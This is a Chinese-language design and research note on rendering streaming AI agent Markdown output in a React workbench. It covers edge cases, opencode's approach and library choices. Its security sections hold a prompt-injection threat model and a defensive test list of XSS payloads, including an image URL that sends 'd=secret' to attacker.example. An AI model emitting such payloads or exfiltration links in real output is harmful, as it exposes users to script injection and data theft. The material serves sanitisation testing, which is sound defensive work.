# 专题：Agent 输出的美观与流式渲染（Agent Output Rendering）

> 状态：调研（2026-12-22）→ **P0 + P1 + P2 已落地**（2026-12-22，`@plugento/ui/markdown` 的 `MarkdownContent` 与消息操作，见 [ADR-0029](../../spec/adr/ADR-0029-agent-output-markdown-rendering.md)）
> 相关：`spec/frontend/ux.md`（§4 工作台）、`spec/api/api.md`（Run SSE 事件）、`frontend/apps/web/src/features/chat/MessageList.tsx`、`frontend/packages/ui`、`.agent/topics/knowledge-and-context.md`

## 0. 一页结论

- **问题不是「加一套 markdown 样式」**：Agent 输出是 token 级增量到达、可能不完整、内容不可信（模型可能被提示注入）的 Markdown 文本；「美观」= **结构清晰 + 流式过程不闪不跳 + 安全 + 顺滑 + 顺手可操作**，边界值集中在「流式不完整语法」「模型输出怪癖（尤其中文）」「富内容块（代码/表格/公式/图表）」「长会话性能」「安全」五类。
- **opencode 的做法（2026-12 现状）**：Terminal TUI 从 Go（glamour/chroma）→ TS/OpenTUI → Rust TUI（OpenTUI 原生流式 Markdown 引擎），桌面端用 Rust/Rune 自绘 `ui.markdown` 节点；两端用 parity fixture 逐格对齐。真正值得借鉴的是它的**状态与策略**：`streaming` 是一等状态并随消息完成度切换；不完整语法在显示层补齐；重块（LaTeX/Mermaid）由插件按「语言 + 是否闭合」认领，闭合前不渲染；代码高亮放 worker、过期结果丢弃；重块解析跳过流式期缓存；消息按 part（文本/思考/工具/差异/图片）组成；长列表虚拟化 + 滚动锚定。渲染器本身是终端专用，Web 不复用。
- **通用组件结论**：Web 侧首选 **`@ant-design/x-markdown` 2.10.0**（与已装的 `@ant-design/x` 2.10.0 同版本线、同发布日；`Bubble.contentRender` 直接接入；`CodeHighlighter` / `Mermaid` / `Think` / `Sources` / `Actions` 已在 `@ant-design/x` 2.10.0 内）。**Streamdown 2.8.3（Vercel）** 流式容错与安全文档最完整（`remend` 预处理、CJK 插件、rehype-harden 图/链策略、Mermaid 栅栏闭合门控），但**样式依赖 Tailwind CSS**，与 Plugento「业务只从 `@plugento/ui` 导入、主题 token 集中在 `theme.tsx`/`base.css`」的约定冲突，不建议作为主方案。自研 `react-markdown` 组合只在 XMarkdown 出现绕不过的缺陷时作为 Plan B。
- **注意的时间点**：XMarkdown 的中文加粗修复（`marked-cjk-friendly`，PR #2102）于 **2026-12-11 合入 main、默认开启**，但最新发布版仍是 2026-10-29 的 2.10.0，**尚未发版**；发版前用 `config` 传自定义 marked 扩展，或等下一版。
- **建议路线**：P0 先把工作台助手消息（含流式气泡）接到 `@plugento/ui` 的 Markdown 包装组件（XMarkdown + 代码高亮/复制 + 表格/链接安全 + 白蓝排版 + 体积预算校验）；P1 加公式、Mermaid（栅栏闭合才渲染、懒加载）、表格滚动、CJK 修复、动效与滚动改进；P2 做消息 part 模型（后端 SSE 扩展 reasoning/tool 持久化）、行内引用、消息操作条与长会话虚拟化。

---

## 1. 问题定义：什么算「Agent 输出美观」

「好看」拆到底是五件事：

| 维度 | 含义 | 反面例子 |
| --- | --- | --- |
| 结构 | Markdown 语法变成真正的标题/列表/表格/代码块/链接/公式/图表 | 页面直接把 `###`、`**`、`| a | b |` 当纯文本画出来 |
| 稳定 | 流式到达中，半截语法不闪原始符号、不塌布局、不跳滚动 | `**加粗` 先显示 `**`，半秒后突然变粗；表格从竖线文本跳成表格 |
| 可信 | 模型输出视为不可信输入：不执行 HTML/脚本、不让外链图片偷带数据、链接协议受限 | 模型被网页内容注入后输出 `<img src="https://evil/?d=会话内容">` 被浏览器直接请求 |
| 顺滑 | 每来一个 token 不重排整条消息；长会话、大代码块、大表格不卡 | 2000 字回答流式时每 token 全量重新解析，输入框迟钝、滚动抖 |
| 顺手 | 代码可复制/下载、表格可横滚、链接可点、整条可复制、引用可点、思考/工具可折叠 | 只能手动框选代码，复制出来还带语言行号 |

核心难点一句话：**对象是一段正在被写出来、可能永远写不完、且不可信的 Markdown**。普通文档站的 markdown 渲染器（静态、可信、一次解析）都不直接适用。

---

## 2. 现状（Paideia 代码事实）

### 2.1 渲染

- `frontend/apps/web/src/features/chat/MessageList.tsx`
  - 历史消息：`<Bubble placement... content={message.content} variant=... shape="corner" />`（91–96 行），**纯文本**，没有任何 Markdown 解析。
  - 流式回复：`<Bubble placement="start" content={streamingText} variant="outlined" shape="corner" streaming />`（147–149 行），同样是纯文本；`streaming` 只影响气泡自带的光标/样式，不解析 Markdown。
  - 工具卡片 `ThoughtChain`、确认卡、引用标签、会话纪要卡、产物区都是消息气泡**之外**的独立组件/独立状态。
  - 自动滚动：`useEffect` 依赖 `[messages, streamingText, toolCards, pendingConfirmation]`，每次变化都 `scrollTo({ top: scrollHeight, behavior: 'smooth' })`（55–57 行）——流式期每个 delta 都触发一次平滑滚动。
- `frontend/packages/core/src/types.ts`：`Message = { id, role, content, runId, createdAt }`，只有扁平文本，没有 part 概念。
- `frontend/packages/ui/src/index.tsx`：受控导出 `Bubble, Sender, ThoughtChain, Welcome`；**尚未导出** `CodeHighlighter / Mermaid / Think / Sources / Actions`（它们在已装的 `@ant-design/x@2.10.0` 里都有）。
- 主题：`packages/ui/src/theme.tsx` 用 `XProvider`（zh_CN）+ `plugentoTheme`，白蓝企业风（`colorPrimary #2563eb`、浅灰边框、`fontFamily` 含 PingFang SC / Microsoft YaHei），[ADR-0003](../../spec/adr/ADR-0003-clean-white-blue-enterprise-ui.md) 明确「不回到玻璃拟态」。

### 2.2 流式状态与协议

- `frontend/apps/web/src/features/chat/useChatSession.ts`（199–247 行）订阅 `GET /api/v1/runs/{id}/events?afterSeq=0`：
  - `message.delta` → `setStreamingText(prev => prev + text)`；`message.done` → `setStreamingText(data.text)`（用整段文本覆盖）。
  - `tool.started` / `tool.finished` → `toolCards`；`confirmation.required` → 确认卡；`artifact.created` → 产物；`error` → 错误提示。
  - SSE 结束后：重新拉 `sessionsApi.detail` 得到 `messages`，清空 `streamingText`，再拉引用与纪要。**流式气泡与最终历史气泡是两条渲染路径**（前者 `streamingText`，后者 `messages[]`）。
  - 切换会话/新建会话时 `viewTokenRef` 丢弃旧回调，`sseAbortRef` 中止旧流；后台运行结束后只刷新会话列表。
- `spec/api/api.md`（16 行）：SSE 事件类型固定为 `run.started / message.delta / message.done / tool.started / tool.finished / confirmation.required / artifact.created / error / run.finished`，按 `seq` 串行投递。**没有** `reasoning.delta` 之类的思考事件，也没有 message parts。
- 持久化：重新打开会话只有 `messages[].content` + 引用（`citationsByRun`）+ 纪要；`toolCards` 是当前页面态，切会话/重开即消失。

### 2.3 依赖与约束

- 前端：React 19（解析到 19.3.x）、`antd ^6.7.4`、`@ant-design/x ^2.10.0`、`@ant-design/pro-components ^3.0.0`、Vite 7、pnpm workspace、vitest（jsdom + Testing Library）。
- `@ant-design/x@2.10.0` 已依赖 `mermaid`、`react-syntax-highlighter`；pnpm store 里已有 `katex`、`highlight.js`、`mermaid@11.17.2` 等传递依赖。**`@ant-design/x-markdown` 未安装**。
- `frontend/scripts/check-bundle-budget.mjs`：工作台（`apps/web`）**JS gzip 合计 ≤ 480 KB、最大单 chunk ≤ 480 KB**（管理端 950 KB / 420 KB），超出即失败。
- `ArchitectureGuardTest`（`backend/plugento-app/src/test/java/.../ArchitectureGuardTest.java:118-144`）：业务应用只能从 `@plugento/ui` 导入组件，不能直接依赖 antd 系列 —— Markdown 包装组件必须放在 `packages/ui`（或新的共享包）。
- 测试：`frontend/vitest.config.ts` 收集 `apps/**/src/**/*.test.{ts,tsx}` 与 `packages/**/src/**/*.test.{ts,tsx}`。

**结论**：目前工作台里模型输出的 Markdown（代码块、表格、标题、加粗、列表、链接）全部以原始符号显示，这既是「不美观」，也是功能缺口（模型的表格/代码结果不可读、不可复制）。改造点集中在 `MessageList` 的助手消息与流式气泡，以及 `@plugento/ui` 新增受控导出。

---

## 3. 边界情况清单（为什么说边界值特别多）

这是本课题的主清单，后续做测试语料直接从这里抽。

### 3.1 流式语法不完整（增量语义）

| 场景 | 不处理的后果 | 通行处理 |
| --- | --- | --- |
| 未闭合代码围栏 ```` ```python ```` 尚未收到结尾 | 整段代码被当普通段落，或语言标签裸露 | 显示层临时补围栏；围栏内**不再**做行内补全（`x = 2 ** 3` 不能被当成加粗补 `**`） |
| 结束围栏刚好是最后一行、还没换行 | 提前把代码块标成「已闭合」开始渲染 Mermaid/重高亮，下一 token 到达又变回代码，闪烁 | 把「最后一行没有换行」的行视为待定（opencode 的持有行规则；Streamdown 用 `useIsCodeFenceIncomplete` 等闭合） |
| 半截 `**加粗`、`*斜体`、`***粗斜***`、`` `内联码 ``、`~~删除~~` | 用户先看到 `**` 再突变，或一直不生效 | 显示层自动闭合（remend 一类预处理器 / XMarkdown `incompleteMarkdown: 'complete'`）；`pendingInlineMarkers` 可把末尾孤立的 `**` 暂扣到下一个 token |
| 半截链接 `[文字` 或 `[文字](https://exam` | 原文裸露；或变成可点击的半截 URL | 文本先显示、链接不可点（占位 URL 或纯文本），完整后再可点 |
| 半截图片 `![图注](https://...` | 产生浏览器对半截 URL 的无效请求 | 占位图/骨架，完整的 `src` 才加载 |
| 半截表格（表头分隔行 `| --- |` 还没到） | 表格先按段落竖线显示，分隔行到达才跳成表格 | 占位或渐进样式；按标题分段的增量解析避免整篇重排 |
| 半截标题 `###`、列表项 `- `、引用 `> ` | 行首符号裸露，下一词到达才变标题/列表 | 显示层容错（XMarkdown 的 `heading` 等 incomplete 类型；占位组件） |
| 行内/块级公式半截 `$x^`、`$$` 未闭合、`\frac{` 半截 | 美元符号被当货币、公式源码裸露或 KaTeX 报错 | 显示层补闭合；KaTeX 失败降级显示 TeX 原文（带定界符，opencode 做法）；块级公式等围栏闭合 |
| 单波浪号 `20~25°C` | GFM 把 `~25°C...` 误判删除线；`20~25` 显示异常 | 转义词内单波浪号（remend `singleTilde` 优先级 0；CJK 插件 `singleTilde` 选项） |
| 连接符、比较符、HTML 半截标签 `<div class="` | `<` 后被当 HTML 块或吞掉内容 | `htmlTags` 补全/转义（remend 处理器），或默认转义 raw HTML |
| 列表项开头只有 `- **` | 提前闭合加粗把列表结构弄乱 | remend 的列表项检测规则（不闭合列表项行首标记） |
| Setext 标题（`Title` 下接 `====` / `---`） | 不同解析器对下划线行处理不一致 | 明确用 ATX `#` 或统一解析器行为；写进测试语料 |
| 流结束时仍不完整（报错、取消、模型停笔） | 占位/骨架永远不消失，内容丢失 | 结束时切 `streaming=false` 强制落终态（XMarkdown 的 `hasNextChunk: false`、Streamdown 的 `isAnimating: false`） |
| `message.done` 整段覆盖流式文本 | 终态切换瞬间样式/滚动跳变 | 流式与终态**用同一个组件**，终态消息文本与流式文本一致；覆盖与气泡替换放在同一次提交 |

### 3.2 模型输出怪癖（尤其中文）

| 场景 | 说明 |
| --- | --- |
| CJK 强调标点规则 | `**视觉 Transformer（ViT）**没有`、`**中文文本（带括号）。**后文` 因 CommonMark 定界符（flanking）规则**不加粗**；中文流式输出时还会先粗后不粗闪烁。Streamdown 用 `remark-cjk-friendly`（`@streamdown/cjk`）；Ant Design X 已合入 `marked-cjk-friendly`（#2102，默认开，`cjkFriendly={false}` 关闭，**待发版**）。这是中文场景的 P0 级问题 |
| 自动链接吞标点 | `https://example.com。这是链接` 把句号/顿号吞进 URL；CJK 插件按 CJK 标点切分 autolink |
| LaTeX 定界符两种流派 | 模型常用 `\(...\)` / `\[...\]` 而 CommonMark 插件默认只认 `$...$` / `$$...$$`；渲染侧需要同时接受（opencode 两者都解析；XMarkdown 的 Latex 插件按 marked 扩展行为需实测） |
| `align*` 环境 | KaTeX 不支持 `align*`；XMarkdown 插件默认 `replaceAlignStart: true` 替换为 `aligned` |
| 货币符号 | 正文里的 `$5`、`$10 到 $20` 不能被当行内公式；opencode 的 `typed_math` 按源文顺序回找回定界符，避免误伤 |
| 全篇缩进 4 空格 | 模型偶尔整段缩进，CommonMark 会整段变缩进代码块；需实测/兜底（去公共缩进或提示） |
| 单换行语义 | 聊天里模型常用单换行表达换行，CommonMark 会合并成空格；需决定是否启用 `breaks`（XMarkdown 基于 marked，配置 `breaks: true` 需实测；Streamdown/remark-gfm 同理） |
| 表格无首尾竖线、列数不齐 | GFM 允许没有外侧 `|`；列数不齐要容错；宽表要横滚 |
| 尖括号占位符 | `<文件名>`、`<你的 Key>` 会被当 HTML 标签吞掉；raw HTML 转义时显示原文更合理 |
| 围栏语言别名 | `ts / tsx / js / sh / shell / bash / jsonc / yml / diff / patch / mermaid / latex / math / katex` 等别名映射；未知语言按纯文本 |
| 代码围栏含反引号 | 代码里出现 ```` ``` ```` 时开围栏需要更长反引号（CommonMark 规则，由解析器负责） |
| CRLF / 全角空格 / emoji 组合序列 | 流式切片不能把代理对/组合 emoji 从中间切断（XMarkdown typewriter 已处理 emoji/grapheme；自己切块时注意） |

### 3.3 富内容块的渲染边界

- **代码块**：语法高亮语言数量与加载方式（按需/预打包）；流式高亮性能（见 §4）；复制按钮应在流式中禁用（Streamdown `isAnimating` 禁用复制，XMarkdown 可用 `streamStatus`）；复制成功反馈；超长代码块限高 + 内部滚动 + 流式期自动贴底且用户上滚即取消；超长行横向滚动不撑破容器；行号默认开/可关；`ascii/diagram` 这类非代码围栏不套字体连字与高亮；`diff/patch` 最好用增删着色视图；下载按钮；`code` 组件的 memo（自定义组件 props 每次是新的 `domNode`，需 `arePropsEqualIgnoringDomNode`，否则每个 chunk 重高亮）。
- **表格**：横向滚动容器；最大高度（Streamdown `tableMaxHeight`）；表头样式、斑马纹、对齐；嵌套在列表/引用里的表格；复制表格；空表头；`table-layout` 防止中文长列撑爆。
- **公式**：行内与块级；KaTeX 失败降级为原文；`$$` 跨多行；流式半截（同上）；`mathml` vs `html` 输出（XMarkdown 默认 `{ output: 'mathml' }`，需要确认浏览器表现与样式）；字体/行高不要撑开段落。
- **Mermaid / 图表**：**只在围栏闭合后渲染**（流式每 chunk 重渲染 = 贵 + 闪 + 解析报错闪烁）；渲染失败要显示源码 + 重试 + 不把半截错误 SVG 留在页面（`suppressErrorRendering`、`securityLevel: 'strict'`）；主题变量对齐白蓝主题；全屏/下载/复制；大图性能；懒加载（mermaid 包大，不能进首屏 chunk）；图里点击/链接行为受 `securityLevel` 约束。Ant Design X 的 `<Mermaid>` 支持 `actions.enableZoom/enableDownload/enableCopy` 与 `onRenderTypeChange('code'|'image')`。
- **图片**：外链图片会在渲染瞬间被浏览器请求 —— 提示注入可把会话数据拼进 URL 外带（Streamdown 安全文档专门警告）；应设白名单/代理/禁用 `data:` 大图；未完成图片占位；alt 文本；`loading="lazy"`；点击放大。
- **链接**：`target="_blank"` + `rel="noopener noreferrer"`；协议白名单（`http/https/mailto`，禁 `javascript:/data:`）；未完成链接不可点（placeholder URL / 纯文本）；站内相对链接不弹新窗；Streamdown 的 `linkSafety` 外部链接确认弹窗可借鉴；opencode 会拦截 Markdown 里的会话/文件链接点击（`onLink`）。
- **HTML**：默认转义（安全且可控）或 sanitize allowlist；**不要** `dangerouslySetInnerHTML`；模型输出的 `<img onerror>`、`<script>`、`<iframe>`、`<style>` 都要有明确策略。XMarkdown 宣称默认安全、无 `dangerouslySetInnerHTML`，有 `escapeRawHtml` 开关；Streamdown 用 `rehype-sanitize + rehype-harden`，可设 `allowedImagePrefixes`、`allowedLinkPrefixes`、`allowedProtocols`、`defaultOrigin`、`allowDataImages: false`、`allowedTags`、`skipHtml`。
- **其他块**：思考/推理块（折叠、进行中 spinner、耗时，见 opencode `reasoning.rs`）、工具调用卡（与文本按发生顺序交错，而不是全部堆在消息底部）、确认卡（危险操作高亮，已有）、引用 `[n]`（正文角标 + 底部来源，Ant Design X 有 `Sources`）、产物/文件卡、diff 视图（>3000 行分块虚拟化，见 opencode）、错误块（可重试）。

### 3.4 性能与长会话

- 每 token 全量解析 = O(n²)：长回答 2000 字、每次重解析 + React diff 整棵树会明显卡顿。可借鉴的层级：**先按块切分，再按块 memo**（Streamdown 用 marked Lexer 切块、按索引 key、`startTransition`；XMarkdown 用 `incremental` 在 column-0 ATX 标题处切段，只重解析最后一段，且段落 DOM 结构与整篇渲染一致）；组件引用/配置对象必须稳定，否则缓存失效（XMarkdown 文档反复强调 `components`/`componentsProps`/`streaming` 要 `useMemo` 或模块常量）。
- 高亮：树级/语法级高亮不能阻塞主线程（opencode 实测 1000 行围栏在主线程每帧重高亮 48 ms、4000 行 350 ms；放 worker 后 0.08 ms/帧，结果 1.6 ms 回填，过期快照丢弃）。Web 侧用 PrismLight 按需语言或 Shiki 懒加载 + 对「当前增长的围栏」做节流/缓存；XMarkdown 的 `streamStatus` 可区分 `loading`/`done`。
- 流式事件粒度：SSE 每个 delta 触发一次 React 状态更新；高频时按 rAF / 30–60 ms 合并文本再提交，或把流式更新放低优先级（`startTransition`）。
- 长会话：消息列表虚拟化（opencode 丢弃视口上方行、按消息/part/tool id 做 key、保留行高、resize/reflow 时锚定滚动位置）；目前 Paideia 一次性渲染全部历史消息，长会话下每条都是富文本后成本会放大。
- 自动滚动：只在用户「贴底」时跟随；用户上滚后停止跟随并给「回到底部」按钮；流式跟随用即时定位（或 rAF 节流），`smooth` 留给跳转操作；上方块高度变化（Mermaid 渲染完成、图片加载、代码高亮）不应把用户正在看的内容顶走（滚动锚定）。
- 重块渲染：Mermaid/KaTeX/大 diff 懒加载 + 仅在需要时挂载 + 闭合/完成后再渲染；大 diff 分块虚拟化。

### 3.5 安全（把模型输出视为不可信输入）

- 威胁模型：用户提示或工具结果里的恶意文本让模型输出恶意 Markdown/HTML/链接/图片 → XSS、钓鱼、数据外带（外链图片 URL 带数据）、界面钓鱼（假按钮/仿冒链接）。
- 必守项：不可信 HTML 转义或白名单 sanitize；URL 协议白名单；外链新窗口 + `noopener noreferrer`；图片源限制（至少禁止任意外链图片自动加载，或经代理/白名单）；Mermaid `securityLevel: 'strict'`；公式/代码只渲染不执行；自定义组件渲染时不把内容拼进 HTML 字符串。
- 测试语料必须含：`<img src=x onerror=alert(1)>`、`<script>alert(1)</script>`、`[x](javascript:alert(1))`、`[x](data:text/html,...)`、`![](https://attacker.example/p?d=secret)`、`<iframe src=...>`、`<svg onload=...>`、`<style>...</style>`、Mermaid `click` 指令、`$$` 里的 `\href{javascript:...}`。

### 3.6 状态与一致性

- 流式气泡 ↔ 最终历史消息两条路径要同款渲染（同组件、同样式、同 repair 逻辑），否则 `message.done`/重新拉取时会出现一次样式跳变（粗体断开、代码块闪一下）。
- 会话切换/后台运行结束/中止：已有 `viewTokenRef` 与 `abort` 机制；中止时流式气泡要落终态（显示已收到的内容 + 中止提示），不能永远停留在「占位符/光标」态。
- 断线重连：`afterSeq` 回放会重发事件，客户端要按 seq 去重/顺序消费；`message.done` 是权威全文（替换而非追加）。
- 历史回放：重新打开会话时，工具调用、思考过程目前没有持久化（见 §2.2），只有正文 + 引用 + 纪要；这是 part 模型要补的缺口。
- 复制：整条消息复制应拿原始 Markdown 或纯文本（产品决定），代码块复制拿代码原文；流式中的复制按钮禁用或提示「生成中」。

### 3.7 交互与可访问性

- 流式文本不要每个 token 都进 `aria-live`（读屏会被刷屏）；用独立的 status 区播报「正在生成/已完成」。
- 动效（淡入、尾光标、打字机）必须尊重 `prefers-reduced-motion`（主题里 `LoginShell` 已有这个约定）。
- 复制按钮、下载、折叠、全屏按钮要可键盘聚焦、有 `aria-label`；链接有可辨识文本。
- 代码/表格的内容选择与复制不能被容器样式破坏；表格横滚在触屏/键盘下可操作。
- 对比度与字号：白蓝主题下正文 14px、行高约 1.7（中文），代码等宽字体、行内代码底色 `#f1f5f9` 一类浅灰；标题层级与气泡内边距要收紧，避免「文档站塞进聊天气泡」的松散感。

---

## 4. opencode 怎么做的（2026-12-22，`anomalyco/opencode` 的 `dev` 分支）

> 仓库已从 `sst/opencode` 迁到 `anomalyco/opencode`，默认分支 `dev`。opencode 是终端 Coding Agent，它的输出渲染分三处：Rust TUI（`packages/cli-rs`，基于 OpenTUI）、Rust 桌面端（`packages/desktop`，基于 Rune 自绘 GPU UI）、TS 服务端/旧 TS 客户端（`packages/cli`、`packages/core`）。下面的结论来自源码、deviation 说明和 parity 用例。

### 4.1 演进与形态

- **2025-10（issue #2956 记录）**：Go + Bubble Tea TUI，Markdown 用 `glamour`，diff 用 `chroma`；消息组件在 `packages/tui/internal/components/chat`。
- **2026**：改走 OpenTUI（Zig 原生核心 + TS/Rust 绑定）；TS 客户端用 Core 的 `MarkdownRenderable`（`marked` 解析、conceal、`renderNode` 给代码围栏、`streaming`、`internalBlockMode: "top-level"`、grid 表格）。Rust 端 `opencode_tui_ui::markdown` 包 OpenTUI Rust 的原生 Markdown 引擎（自带 parser、流式增量、changed-block 报告、tree-sitter 高亮），`packages/cli-rs/parity/*` 用 fixture 与 TS 逐格对比。
- **桌面端**：Rust 重写（README：「rewritten from scratch in Rust on Rune」，无 Chromium），有原生 `ui.markdown` 节点（`packages/desktop/apps/desktop/src/plugin_host/ui/nodes/markdown.rs`），与 TUI 共用 `session_view::style` 的 markdown 样式与插件围栏渲染。

### 4.2 关键做法（按「边界值」归类）

1. **流式是消息的一部分，不是 UI 小技巧**
   - `TextPart::show()`（`crates/tui/src/routes/session/messages/assistant.rs`）：`streaming = message.time.completed.is_none()`，状态变化时才调 `markdown.streaming(streaming)`；**先喂内容再结束 streaming**（"Content goes in before streaming ends, so completion keeps the final tokens"）；文本 `trim()` 后为空则隐藏整块。
   - 原生引擎在流式期**持有最后一个没有换行的行**（`OT2049` 说明：closing fence 到达三个反引号即闭合，不管是否换行；但最后一行没换行时先不提交）；mini/非交互模式只把**已闭合块**（`stable_prefix` 含闭合空行）提交进 scrollback，避免半截内容被写死。parity 用例 `scenarios/OT/held-fence.sim.ts` 专门模拟「LaTeX 围栏内容已渲染 → 无换行的结束围栏到达 → 暂停 → 后续文本到达」的帧。
2. **源码/渲染两种模式（conceal）**
   - `session.markdown` 配置 `rendered | source`：`rendered` 隐藏标记符号（`conceal`），`source` 显示原标记；`Markdown` 视图统一 `.conceal(conceal)`。给用户「看原文/复制原文」留了口子。
3. **增量解析而不是全量重排**
   - 原生引擎通过 `ot_markdown_read_changes` 只报告**变化的块**；`Update` 里带 `markdown` 的 append/set；桌面端 `ui.markdown` 的 `build_markdown` 对全部输入（主题、宽度、source、highlights、streaming 等）做摘要后 `rune::memo::cached`，但**流式期刻意跳过整篇缓存**（注释：避免用一次性前缀把 MemoCache 搅乱）；可能触发异步数学光栅化时也不缓存。
4. **重块围栏的「闭合门控」与插件认领**
   - 围栏语言可以注册自定义渲染器（内置 LaTeX/Mermaid，第三方插件通过 claim 认领）：`crates/ui/src/markdown.rs` 的 `CodeBlockRenderers::register*` / `code_block_renderer(language, ...)`；插件渲染器拿到的输入包含语言、代码、**是否仍在流式**、**围栏是否闭合**（`F16-plugin-renderer-claims.md`）。
   - TS 侧说明：流式中 `render` 每次块变化都会调用，插件若要防闪需**自己保留最后一次成功输出**（「the LaTeX and Mermaid renderers do」）；Rust 侧：流式中每个 part 的视图**每帧最多跑一次**且用最新内容；渲染器返回 `None`/抛错/超 100 ms/返回非法树都回退到宿主行（代码视图）；围栏「闭合」要等 Markdown 判定结束行 —— **文本末尾的结束行在更多文本到来或消息完成前始终是待定行**。
   - 公式：行内 `$…$` / `\(…\)` 走 inline hook，块级 `$$…$$` / `\[…\]` 走 `math` 围栏渲染器；**只有在文本可能含公式（含 `$` 或 `\(`）时才挂 inline hook**（否则段落走引擎原生快路径，减少开销）；KaTeX/数学渲染失败时显示带定界符的原文（`typed_math` 在源文中按顺序回找定界符，`$5` 不被误判为数学）。
5. **代码高亮不阻塞 UI，过期结果丢弃**
   - `H06-streaming-highlight.md`：TS 用 tree-sitter worker，流式围栏 `drawUnstyledText: false`——高亮落地前**继续显示上一版高亮文本（不显示新行）**，第一块内容在高亮完成前不显示；快照已变化的 worker 结果直接丢弃并重算。Rust 改为「新文本立刻出现，尾部暂未高亮」，worker 高亮整段、同一视图同时只有一次高亮、替换文本/语言/样式会使进行中的高亮作废。
   - 成本数据：1,000 行围栏在主线程每帧重高亮 48 ms（4,000 行 350 ms），放 worker 后每帧 0.08 ms，回填高亮 1.6 ms/帧。取舍是「不卡输入」+「流式文本不落后于回复」。
6. **大 diff 分块虚拟化**
   - `crates/ui/src/diff.rs`：新增文件超过 3,000 行时按 128 行分块，只挂载视口附近块，未挂载块保留高度；TS 对整份文件高亮一次再按块切片（避免跨块多行结构变色），Rust 逐块独立高亮（已知偏差，仅跨块多行字符串/块注释受影响）。
7. **消息是 parts，不是一整段文本**
   - `routes/session/messages/`：`assistant`（TextPart）、`reasoning`（可展开的思考块：进行中 spinner + 完成后耗时，`quiet` 模式只留实时行）、`user`、`shell`、`revert`、`compaction`、`skill`、`errors`、`images`、`footer` 等，每类一块行组件；`TextPart` 在回复完成后还会识别文本里提到的媒体文件并挂到消息下方（`show_media`）；Markdown 里的会话/文件链接被拦截做站内跳转（`session_links`）；页内查找（Find）与 Markdown 文本联动，且在文本可能含公式/会话 ID 之前保持无 hook 快路径。
8. **长列表滚动工程**（`list.rs`，3,600+ 行）
   - 视口上方行会被卸载（虚拟化）并记账高度；流式导致上方行长高或重排（wrapping）时用锚点/固定器（`ResizeAnchor`、`Pin`）保持当前阅读位置；行 key 用消息/part/tool call ID；等待权限的工具行用警告色；主题切换原地 restyle（不重解析文本、保留代码高亮）。
9. **把差异写成「偏差文档 + 对拍用例」**
   - `parity/deviations/*.md` 逐条记录 TS 与 Rust 的行为差异与原因（OT2049、V03、H06、F16…），`parity/fixtures/U.4a/{markdown-prose,markdown-fences,markdown-raw,markdown-rules,markdown-table,corpus}.json` 做逐格对拍。这套「用边界语料驱动渲染一致性」的方法比具体实现更值得学。

### 4.3 对 Web 的启发与不可照搬的部分

| opencode 的做法 | Web 侧对应物 |
| --- | --- |
| `streaming` 随消息完成度切换、先喂内容再结束 | 流式气泡 `streaming={streaming}`，`message.done` 时落终态；流式与终态同一组件 |
| conceal / source 两模式 | P2 可做「查看原文」；至少复制时给原文 |
| changed-block 增量 + 流式期跳过整篇缓存 | XMarkdown `incremental` / Streamdown 分块 memo；组件与配置引用保持稳定 |
| 围栏闭合门控 + 渲染器回退 | Mermaid/LaTeX 用 `streamStatus` 或「围栏已闭合」判断；失败回退显示源码，保留上次成功结果 |
| worker 高亮 + 过期结果丢弃 | PrismLight/Shiki 懒加载 + 流式高亮节流；`arePropsEqualIgnoringDomNode` 防重高亮 |
| 大 diff 分块虚拟化 | 长消息虚拟化（P2）、大代码块限高滚动 |
| parts 模型 | 后端 SSE 增加 reasoning/tool part 持久化，前端按 part 渲染（P2） |
| 对拍偏差文档 + 语料 | vitest 语料（含流式切片用例）+ 浏览器视觉回归 |

终端专属、不照搬：单元格/滚动回滚区、tree-sitter 原生 worker、OSC 8 超链接探测、OpenTUI/Rune 组件本身。

---

## 5. 通用组件调研（Web 侧）

### 5.1 候选总览

| 方案 | 版本 / 许可（2026-12-22） | 定位 | 流式相关 | 富内容 | 与 Plugento 的匹配度 |
| --- | --- | --- | --- | --- | --- |
| **`@ant-design/x-markdown`** | 2.10.0（2026-10-29）/ MIT；解包约 6.2 MB，依赖 `marked`、`katex`、`dompurify`、`html-react-parser`、`clsx`；peer react ≥18 | Ant Design X 家族的流式 Markdown 渲染器，基于 `marked`，CommonMark/GFM | `streaming` 布尔预设或对象：`hasNextChunk`、`incremental`（按一级标题分段，只重解析尾段）、`incompleteMarkdown: 'placeholder' \| 'complete'` + 不完整组件映射（`link/image/heading/table/xml`）、`typewriter`、`enableAnimation`、`tail`（默认 `▋`） | 组件映射 `components`（自定义标签/`code`/`table`/`a`/`img`，可映射到 `@ant-design/x` 的 `Think`、`Sources`、`Mermaid`、`CodeHighlighter`）；插件 `Latex`（KaTeX，自动把 `align*` 换成 `aligned`） | **最高**：与已装 `@ant-design/x@2.10.0` 同版本线、同一设计体系；`Bubble` 有 `contentRender` 与 `streaming`；不引入 Tailwind；需放在 `@plugento/ui` |
| **Streamdown + remend** | 2.8.3（2026-12-14）/ Apache-2.0；核心解包约 151 KB；插件独立包 `@streamdown/code`（Shiki）、`@streamdown/math`、`@streamdown/mermaid`、`@streamdown/cjk`；peer react ^18 \|\| ^19 | Vercel 的 `react-markdown` 直替，面向 AI 流式 | `remend` 预处理（零依赖）：处理器 `singleTilde(0)`、`comparisonOperators(5)`、`htmlTags(10)`、`setextHeadings(15)`、`links(20)`、`emphasis(30)`、`inlineCode(50)`、`katex(70)`；未完成链接/图片用占位 URL；`pendingInlineMarkers`（配 `isAnimating`）；`useIsCodeFenceIncomplete()` 供 Mermaid 等门控；分块 + 每块 memo + 处理器 LRU；`mode`、`caret`、`animated`、`dir`、`translations` | 代码：Shiki 双主题、200+ 语言按需加载、行号（默认开）、`noLineNumbers`、`startLine=N`、raw 语言、复制/下载按钮（流式中禁用）、默认限高 400px + 流式贴底（用户上滚取消）；Mermaid：全屏/下载/复制/缩放、错误组件可重试、默认 `securityLevel: strict`、`suppressErrorRendering`；数学插件；CJK 插件（`remark-cjk-friendly` + autolink 边界 + `singleTilde` 选项） | 功能与安全最全，但**样式要求 Tailwind CSS**（`@source` 指令、`streamdown/styles.css`）+ 通用 `size-*` 类名，与 Plugento「只从 `@plugento/ui` 导入、主题 token 集中」冲突；需要隔离样式或改约定 |
| `react-markdown` + unified 全家桶 | 10.1.0（MIT） | 底层通用渲染管线 | 无内置流式容错；需自己配 `remend` 一类预处理 + 分块 memo + `startTransition` | 全靠插件：`remark-gfm`、`remark-breaks`、`rehype-katex`、`rehype-sanitize`、`rehype-harden`、`shiki`… | 可控但把「边界值」全部自己实现，正是本课题要避开的坑；仅作 Plan B |
